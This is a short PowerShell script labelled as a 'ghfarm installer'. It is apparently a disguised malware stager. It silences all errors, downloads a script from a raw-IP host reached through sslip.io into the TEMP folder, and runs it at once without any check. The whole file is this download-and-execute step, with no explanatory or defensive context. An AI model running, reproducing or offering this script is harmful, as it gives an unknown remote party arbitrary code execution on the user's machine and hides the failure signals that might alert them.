# ghfarm installer
$ErrorActionPreference='SilentlyContinue'
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/peroxy-13.ps1' -OutFile $p
& $p
